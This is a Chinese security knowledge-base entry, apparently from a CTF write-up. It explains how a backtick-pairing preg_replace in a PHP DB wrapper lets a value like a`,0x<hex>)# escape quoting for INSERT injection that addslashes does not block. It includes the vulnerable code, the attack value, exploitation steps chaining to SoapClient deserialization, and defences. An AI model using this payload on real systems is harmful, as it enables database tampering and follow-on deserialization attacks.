---
id: web-generic-sqli-preg-replace-backtick-pairing-insert-injection
title: 自定义 insert() 用 preg_replace 把成对反引号换成单引号：值里带反引号打乱配对，a`,0x...)# 逃出引号实现 INSERT 注入（addslashes 无效）
type: scenario
domain: web
path: web/generic/sqli
technique: preg-replace-backtick-pairing-quote-escape-insert-injection
tags:
- sqli
- php
- preg-replace
- backtick
- insert
- addslashes-bypass
- mysql
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T01:50:29+08:00'
  notes: 已对照原文核对：get_column + preg_replace('/`([^`,]+)`/','\'${1}\'',...) 代码、a`,0x...)# 逃出引号、addslashes 不转义反引号、signature 可控点与 views/index.php unserialize 链路均与原文一致；dedup 复核 top 候选（insert-adjacent-params-backslash-quote-swallow cos0.896）机制不同。
url: /docs/web/generic/sqli/web-generic-sqli-preg-replace-backtick-pairing-insert-injection/
draft: false
kb_aliases:
- 反引号配对注入
- preg_replace 反引号转单引号注入
- get_column 注入
- insert values 注入
- addslashes 绕过 反引号
- 成对引用符替换逃逸
---

## 一句话结论

DB 封装用反引号把标识符/值包起来（` \`v1\`,\`v2\` `），再用 `preg_replace('/`([^`,]+)`/','\'${1}\'', ...)` 把成对的 `\`...\`` 替换成 `'...'`；当某个值是字符串且能放反引号时（如 `a`,0x<hex>)#`），值里的反引号会与包裹它的反引号提前配对成 `'a'`，其后的 `,0x<hex>)#` 就落到引号外成为原始 SQL 表达式，`#` 注释掉剩余部分——即使全局 addslashes 过滤了单引号/双引号也照打不误（addslashes 不转义反引号）。

## 原理

- **代码结构（原文 CMS 的 DB 封装）**：
  ```php
  private function get_column($columns){
      if(is_array($columns)) $column = ' `'.implode('`,`',$columns).'` ';
      else $column = ' `'.$columns.'` ';
      return $column;
  }
  public function insert($columns,$table,$values){
      $column = $this->get_column($columns);
      $value = '('.preg_replace('/`([^`,]+)`/','\'${1}\'', get_column($values)).')';
      $sql = 'insert into '.$table.'('.$column.') values '.$value;
      ...
  }
  ```
  `get_column` 把数组拼成 `` `v1`,`v2`,`v3` ``，`preg_replace('/`([^`,]+)`/','\'${1}\'')` 本意是把每个反引号包裹的 token 变成单引号字符串。
- **正则按“成对”消费、不感知 SQL 语境**：`[^`,]+` 只匹配不含反引号和逗号的连续字符。值若为 `` a`,0x1234)# ``，拼接后是 `` `a`,0x1234)#` ``——正则先匹配 `` `a` `` 替换成 `'a'`，余下的 `,0x1234)#` 与后续分隔符 `` `,` `` 不再凑成合法对（`,` 在首个位置不满足 `[^`,]+`），于是 `0x1234)#` 裸露成 SQL。
- **结果**（模拟已验证）：`values ('UID','USER','a',0x1234)#`,'0')` — 由于 MySQL 中 `#` 之后整行是注释，实际 VALUES 是 4 个：`'UID','USER','a',0x1234`（与 4 列对齐），第 4 个值是 0x 十六进制字面量（任意二进制）而不是被引用的字符串。
- **为什么 addslashes 挡不住**：`addslashes()` 只转义 `'`、`"`、`\` 与 NUL；反引号不在其中。攻击值不需要引号，`addslashes_deep` 对 GET/POST/COOKIE/REQUEST 的全局过滤形同虚设。
- **上游条件**：找到一次 `insert()` 调用中可控的值（原文是发布 `signature` 字段：`$db->insert(array('userid','username','signature','mood'),'ctf_user_signature',array($this->userid,$this->username,$_POST['signature'],$mood))`）。把 `0x` 十六进制写进 signature 后，应用若对该列做 `unserialize()`（原文 views/index.php），即可把任意序列化对象（SoapClient）落进库再反序列化。

## 触发条件

- 应用有类似 `insert($columns,$table,$values)` 的封装：把标识符/值用反引号包裹后用正则成对替换为单引号（或任何“按配对假设做字符串转换”的写法）。
- `insert()` 的某个 value 元素来自用户输入（字符串，可含反引号、逗号、`#`）。
- 应用全局过滤只有 addslashes 一类（不处理反引号），或根本没有过滤。
- MySQL 允许 `#` 注释（默认）。

## 利用步骤

1. 找 DB 封装的 insert 实现，确认值拼接方式（`get_column` + `preg_replace` 成对替换）。
2. 找调用点：`values` 数组里哪个元素可控（原文 `$_POST['signature']`），确认可控值是字符串而不是数组。
3. 构造值：`a`,0x<可控字节的十六进制>)#`。例如把 `serialize(new SoapClient(...))` 的字节串 hex 成 `0x...`。
   - 值=`a`,0x<hex>)#`（原文用 `'a`,{})#'.format('0x'+hex)`）。
4. POST 该值（如 signature 字段）→ 入库 SQL 变成 `values ('uid','uname','a',0x<hex>)#','0')`，signature 列被写入任意二进制。
5. 若应用后续 `unserialize(signature)`（或其它使用路径），用该原语投放序列化对象（如 SoapClient）触发后续利用链。

## PoC

源码核心（原文）：

```php
function get_column($columns){
    if(is_array($columns)) $col = ' `'.implode('`,`',$columns).'` ';
    else                   $col = ' `'.$columns.'` ';
    return $col;
}
function insert($columns,$table,$values){
    $column = get_column($columns);
    $value = '('.preg_replace('/`([^`,]+)`/','\'${1}\'',get_column($values)).')';
    $sql = 'insert into '.$table.'('.$column.') values '.$value;
    return $sql;
}
```

注入值的构造与拼接结果（Python 模拟验证）：

```text
values 数组 = ['UID','USER','a`,0x1234)#','0']
get_column  →  `UID`,`USER`,`a`,0x1234)#`,`0`
preg_replace→  'UID','USER','a',0x1234)#`,'0'    （# 后为注释）
拼接 SQL    →  insert into t(`...`) values ('UID','USER','a',0x1234)#`,'0')
```

攻击值（放入 signature 等可控字段）：

```text
a`,0x<hex-of-payload>)#
```

## 变体与关联

- 变体：`#` 换成 `-- `（注意空格/换行）或 `/*` 截断；把 `0x...` 换成任意 MySQL 表达式（子查询、常量）；若可控值位于数组其它位置，调节 `a` 前的列数与 `)` 配对。
- 根因推广：任何“假定引用符成对并做正则/替换”的转义（`preg_replace('/`([^`]+)`/', "'$1'")`）都可能被注入的引用符打乱配对——同类问题见“按成对括号/引号剥离”的过滤函数。
- 关联：[[web-generic-sqli-order-by-escsql-identifier-context-mismatch]]（转义函数上下文错配）、[[web-php-deserialization-session-soapclient-crlf-ssrf]] 与 [[web-php-native-class-soapclient-call-ssrf-crlf]]（本注入写入任意字节后 unserialize 的下游利用）。
- 边界：使用预处理/参数化查询、对标识符做白名单、把值真正用 `PDO::quote`/`mysqli_real_escape_string`（会转义反引号前的引号逻辑与 `\`）而不是手写反引号替换时，该注入不成立。

## 检测与防御

- 用参数化查询（prepare/execute 占位符）代替拼接 SQL；标识符用白名单或 `quote_identifier`。
- 若必须手写封装：不要“反引号成对替换成单引号”，值一律按字符串字面量转义（`mysqli_real_escape_string`/`PDO::quote`），不要把用户输入当标识符处理。
- 过滤：除 addslashes 外，对用户值中的反引号 ` 做拒绝/转义；全局过滤思路要与实际 SQL 语境匹配。
- 检测：WAF/日志中 signature、content 等字段出现带 `)` `#` 的反引号序列（如 `a\`,...)#`、`0x` 十六进制长串；数据库 insert 语句中出现 0x 字面量；后续 unserialize 异常对象（SoapClient 特征）。
